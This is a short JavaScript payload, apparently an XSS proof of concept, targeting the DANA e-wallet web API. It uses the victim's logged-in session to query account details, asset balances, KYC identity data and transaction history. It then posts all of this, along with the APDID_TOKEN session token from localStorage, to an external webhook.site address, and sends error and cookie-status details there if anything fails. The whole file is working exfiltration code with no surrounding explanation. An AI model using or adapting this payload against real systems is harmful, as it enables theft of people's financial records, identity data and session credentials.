var W = 'https://webhook.site/59c9c532-71f4-4286-ba12-3182164c0e68';
var f = (o, b) => fetch('https://sec.m.dana.id/wallet/api/' + o + '.json', {
  method: 'POST', credentials: 'include',
  headers: {'Content-Type': 'application/json'},
  body: b || '{}'
}).then(r => r.json()).catch(e => ({error: o + ': ' + e}));

var T = [], g = n => f('id.dana.thengine.user.transaction.list.lite',
  '{"transactionQueryType":"COMPLETED","pageNum":' + n + ',"familyAccountMemberIds":[],"orderStatus":[]}'
).then(c => {
  var r = c.result || {};
  T = T.concat(r.liteTransactionListCommonItemDTOs || []);
  return r.hasMore && n < 5 ? g(n + 1) : 0;
});

Promise.all([
  f('alipayplus.mobilewallet.user.information.more'),
  f('alipayplus.mobilewallet.user.asset.queryAssets'),
  f('alipayplus.mobilewallet.user.kyc.queryKYCUserData'),
  g(1)
]).then(([a, b, k]) => {
  var m = a.result || a, A = (b.result || {}).assetDTOs || [], u = (k.result || {}).userInfo || {};
  return fetch(W, {method: 'POST', mode: 'no-cors', body: JSON.stringify({
    session: localStorage.APDID_TOKEN,
    account: m, assets: A, identity: u, transactions: T
  })}).then(z => z.type, e => '' + e)
    .then(z => alert('bal=' + (m.balance||{}).amount + ' tx=' + T.length + ' beacon=' + z));
}).catch(e => {
  fetch(W, {method: 'POST', mode: 'no-cors', body: JSON.stringify({
    error: '' + e, stack: e.stack || '', origin: location.origin,
    cookies: document.cookie ? 'YES' : 'NO',
    apdid: localStorage.APDID_TOKEN ? 'YES' : 'NO'
  })});
});
